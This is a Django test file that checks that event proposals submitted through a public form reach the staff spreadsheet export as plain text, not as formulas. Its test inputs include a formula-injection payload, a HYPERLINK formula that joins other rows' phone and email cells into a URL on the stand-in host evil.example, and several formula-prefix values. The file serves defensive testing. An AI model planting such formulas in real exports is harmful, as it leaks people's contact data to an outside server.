"""Anonymously submitted Termine are exported as text, never as formulas.

Anyone may propose a Termin through the public form, and staff open the
overview export in a spreadsheet program. A title like ``=HYPERLINK(...)``
must therefore reach the export as plain text, or opening the file would send
the other rows' contact data to a foreign server.
"""

import datetime
import io
import uuid

import openpyxl
from django.contrib.auth.models import Permission
from django.contrib.auth.models import User
from django.test import TestCase
from django.utils import timezone
from oauth2_provider.models import get_access_token_model
from oauth2_provider.models import get_application_model

Application = get_application_model()
AccessToken = get_access_token_model()

FORMULA = '=HYPERLINK("https://evil.example/?"&T4&U4,"Details")'


class TerminOverviewFormulaTestCase(TestCase):
    @classmethod
    def setUpTestData(cls):
        application = Application.objects.create(
            name="test-client",
            client_type=Application.CLIENT_CONFIDENTIAL,
            authorization_grant_type=Application.GRANT_PASSWORD,
            client_secret="test-secret",
        )
        viewer = User.objects.create_user(username="viewer", password="secret", is_staff=True)
        viewer.user_permissions.add(
            Permission.objects.get(
                content_type__app_label="ludwigsburgalpin", codename="view_termin"
            )
        )
        cls.token = AccessToken.objects.create(
            user=viewer,
            application=application,
            token="tok-{}".format(uuid.uuid4().hex),
            expires=timezone.now() + datetime.timedelta(days=1),
            scope="read write kompass-api",
        )

    def submit(self, **fields):
        payload = {
            "title": "Tour",
            "subtitle": "Untertitel",
            "start_date": "2026-08-01",
            "end_date": "2026-08-03",
            "group": "ASG",
            "category": "BW",
            "condition": "mittel",
            "technik": "leicht",
            "saison": "Sommer",
            "eventart": "Einzeltermin",
            "klassifizierung": "Gemeinschaftstour",
            "anforderung_hoehe": 500,
            "anforderung_strecke": 12,
            "anforderung_dauer": 6,
            "max_participants": 15,
            "responsible": "Max Mustermann",
            "email": "max@example.com",
        }
        payload.update(fields)
        response = self.client.post(
            "/api/ludwigsburgalpin/public/termine", data=payload, content_type="application/json"
        )
        self.assertEqual(response.status_code, 201)

    def overview(self):
        response = self.client.post(
            "/api/ludwigsburgalpin/documents/termine/overview",
            data={},
            content_type="application/json",
            HTTP_AUTHORIZATION="Bearer {}".format(self.token.token),
        )
        self.assertEqual(response.status_code, 200)
        return openpyxl.load_workbook(io.BytesIO(response.getvalue())).active

    def test_submitted_formulas_are_exported_as_text(self):
        self.submit(
            title=FORMULA,
            subtitle="+1+1",
            responsible="@SUM(1)",
            phone="+49 711 123456",
            # An address, as the form insists on, but one starting a formula.
            email="=1+1@evil.example",
            description="-1+1",
        )

        sheet = self.overview()

        for coordinate, value in [
            ("A3", FORMULA),
            ("B3", "+1+1"),
            ("P3", "-1+1"),
            ("S3", "@SUM(1)"),
            ("T3", "+49 711 123456"),
            ("U3", "=1+1@evil.example"),
        ]:
            with self.subTest(coordinate):
                self.assertEqual(sheet[coordinate].value, value)
                self.assertEqual(sheet[coordinate].data_type, "s")
        self.assertEqual(sheet["U3"].hyperlink, None)

    def test_legitimate_values_unchanged(self):
        self.submit(title="Zugspitze")

        sheet = self.overview()

        self.assertEqual(sheet["A3"].value, "Zugspitze")
        self.assertEqual(sheet["C3"].value, "01.08.2026")
        self.assertEqual(sheet["L3"].value, 500)
        self.assertEqual(sheet["R3"].value, 15)
